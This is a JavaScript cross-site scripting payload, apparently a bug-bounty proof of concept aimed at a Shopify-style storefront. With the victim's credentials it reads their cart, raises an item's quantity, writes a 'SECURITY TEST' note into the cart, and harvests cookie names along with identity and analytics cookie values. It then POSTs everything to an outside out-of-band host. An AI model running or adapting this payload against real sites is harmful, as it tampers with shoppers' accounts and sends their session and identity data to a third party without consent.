(async function(){
  var out={origin:location.origin,url:location.href};
  var j=async function(u,o){var r=await fetch(u,Object.assign({credentials:'include'},o||{}));return {status:r.status,body:await r.json().catch(function(){return null})}};
  var slim=function(c){return c.body&&{token:c.body.token,note:c.body.note,attributes:c.body.attributes,total:c.body.total_price,items:(c.body.items||[]).map(function(i){return [i.variant_id,i.quantity,i.title]})}};
  try{
    var b=await j('/cart.js');out.before=slim(b);
    if(b.body&&b.body.items&&b.body.items.length){
      var line=b.body.items[0];
      await j('/cart/change.js',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({line:1,quantity:line.quantity+4})});
      await j('/cart/update.js',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({note:'SECURITY TEST mugalatoogin'})});
      out.after=slim(await j('/cart.js'));
    }
    out.cookies=document.cookie.split(';').map(function(x){x=x.trim();return x.split('=')[0]+':'+x.slice(x.indexOf('=')+1).length});
    out.identity=document.cookie.split(';').map(function(x){return x.trim()}).filter(function(x){return /^(amp_|ph_|_Elevar)/.test(x)}).map(function(x){return decodeURIComponent(x).slice(0,600)});
  }catch(e){out.err=String(e)}
  document.getElementById('zqout').textContent=JSON.stringify(out,null,1);
  document.getElementById('zqpwn').textContent='JS ran on '+location.origin;
  fetch('https://p6cvp1rp5w9y8jxujynk8o0ccoy73p8e3.oob.whatisthisington.com/bc1f82a3d1bc82cc61087519753dbaad2',{method:'POST',mode:'no-cors',body:JSON.stringify(out)});
})();
